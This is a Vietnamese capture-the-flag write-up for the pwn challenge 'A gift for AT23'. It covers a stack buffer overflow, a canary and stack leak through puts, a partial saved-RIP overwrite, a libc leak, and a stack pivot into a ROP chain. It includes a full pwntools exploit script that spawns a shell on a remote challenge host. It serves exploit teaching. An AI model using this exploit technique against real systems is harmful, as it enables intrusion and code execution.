# A gift for AT23
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  return gift();
}
__int64 gift()
{
  int v1; // [rsp+8h] [rbp-28h]
  int v2; // [rsp+Ch] [rbp-24h]
  char buf[24]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 v4; // [rsp+28h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v1 = 0;
  puts("Welcome to my small gift!");
  while ( v1 <= 1 )
  {
    printf("> ");
    v2 = read(0, buf, 0x40u);
    putchar(10);
    if ( v2 < 0 )
      return 0xFFFFFFFFLL;
    printf("My gift: ");
    puts(buf);
    ++v1;
  }
  return 0;
}
```
- Code của bài khá ngắn gọn và dễ hiểu, bug cũng rất rõ ràng nhìn thì trông như một bài khá dễ có thể xử lý nhanh chóng; tuy nhiên khi giải rồi thì mới thấy bài này không dễ nuốt đến vậy
## Bug
- Bài cho phép chúng ta read vào buf 0x40 byte trong khi buf chỉ có 24 byte
## How to solve
Đây là cơ chế bảo mật của bài 
<img width="1181" height="284" alt="image" src="https://github.com/user-attachments/assets/2faac257-72b2-4675-8170-c9f25b3d0413" />

Ta thấy bài có canary nên đầu tiên ta phải leak canary trước.Nhìn vào stack frame ta dễ dàng thấy được canary nằm ngay bên dưới buf và đặc điểm của canary là có byte đầu null
<img width="782" height="26" alt="image" src="https://github.com/user-attachments/assets/81f1100c-e8c3-41b3-87c4-5df4a6f8d5cf" />

Ta còn có chơ chế của hàm puts là in đến khi nào gặp byte null mới ngừng, vậy chỉ cần ta đè cái byte null đầu tiên của canary là ta có thể leak rồi

<img width="447" height="68" alt="image" src="https://github.com/user-attachments/assets/58a7f6ce-19ce-4a47-85c4-c8850def5d14" />


Ta lại vô tình leak được thêm stack nữa vì stack sẽ ngược với canary là có 2 byte null nhưng lại nằm ở cuối mà chúng lại nằm liền kề nhau nên ta leak được stack luôn

<img width="439" height="64" alt="image" src="https://github.com/user-attachments/assets/e846c31e-0f06-4428-a274-d005111757f7" />


Sau khi leak được canary và stack thì ta tới với lần nhập tiếp theo và cũng là lần nhập cuối trong loop, tuy nhiên ta lại chưa có libc hay gì hết nên không thể get shell.Vậy ta phải làm cách nào đó để chương trình tiếp tục cho ta nhập
- Thì nếu ta để ý kĩ sẽ thấy được saved rip là một địa chỉ binary và còn là của hàm main, mà một địa chỉ binary thì sẽ có 1.5 byte LSB luôn cố định
- Điều đó có nghĩa là nếu ta thay đổi 1 byte cuối cho nó thành lệnh call hàm gift là ta có thể tiếp tục nhập rồi

<img width="1272" height="59" alt="image" src="https://github.com/user-attachments/assets/3db473cb-d7c9-4428-8fe1-f7b4ff308dd3" />

Giờ ta cần phải leak libc thì chỉ cần debug là ta sẽ thấy bên dưới saved rip 16 byte là một cái `libc_start_call_main` mà bài lại cho ta nhập tận 64 byte; vậy là ta có thể dễ dàng leak được libc và tìm ropchain rồi
<img width="1950" height="374" alt="image" src="https://github.com/user-attachments/assets/1672b6f4-1e4c-413e-bbc5-7b8962e13fd7" />

Sau leak libc và tìm ropchain thì ta sẽ nhập thẳng vào saved rip luôn; tuy nhiên với bài này nếu làm vậy thì đúng là vừa đủ byte nhưng sẽ movap.Vậy để giải quyết thì chỉ còn cách nhập ropchain vào trong buf luôn và stack pivot về đó để thực thi là xong 
## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./a_gift_for_AT23_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36', 30011)
else:
    p = process(exe.path)
# GDB()
###        Leak canary,stack        ###
sa(b'> ',b'a'*25)
ru(b'a'*25)
canary=u64(b'\0'+r(7))
print('canary:',hex(canary))
stack_leak=u64(r(6)+b'\0'*2)
print('stack leak:',hex(stack_leak))
sa(b'> ',b'a'*24+p64(canary)+p64(stack_leak-48)+p8(0xab))
# input()
###       Leak libc            ###
sa(b'> ',b'a'*56)
ru(b'a'*56)
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x2a641
print('libc base:',hex(libc.address))
###       Get shell            ###
poprdi=libc.address+0x000000000003d61d
binsh=next(libc.search(b'/bin/sh'))
ret=libc.address+0x00000000000289fe
system=libc.sym['system']
leave=libc.address+0x0000000000029bc9
payload=p64(poprdi)+p64(binsh)+p64(system)
sa(b'> ',payload+p64(canary)+p64(stack_leak-56)+p64(leave))

ia()
```
## Flag
KCSC{https://youtu.be/vpRi8S6uXAg?si=D4W2DF63QkaIVSWo}
## Kiến thức học hỏi được từ bài
Bài rèn cho em khả năng quan sát khi debug và tư duy xử lý tình huống
- Về khả năng quan sát thì nếu không chú ý kĩ thì sau khi leak canary xong em cũng không biết phải làm như nào để get shell vì lúc này vẫn chưa leak được libc.
- Và dù có quan sát được địa chỉ binary ở saved rip nhưng không định hình được phải xử lý như nào cũng như không biết rằng 1.5 byte LSB binary sẽ không đổi thì cũng sẽ không thể giải được

Ngoài ra bài còn rèn luyện cho mình tính kiên nhẫn và không chủ quan.
- Vì bài mới nhìn vô thì trông siêu dễ nhưng khi giải vào cũng thấy nó không đơn giản như ta tưởng tượng.
- Cộng thêm sau khi leak được libc mà lại nóng vội ghi ropchain vào saved rip mà nó lỗi xong lại nôn ra flag dẫn tới không nghĩ ra được cái stack pivot thì cũng là một vấn đề
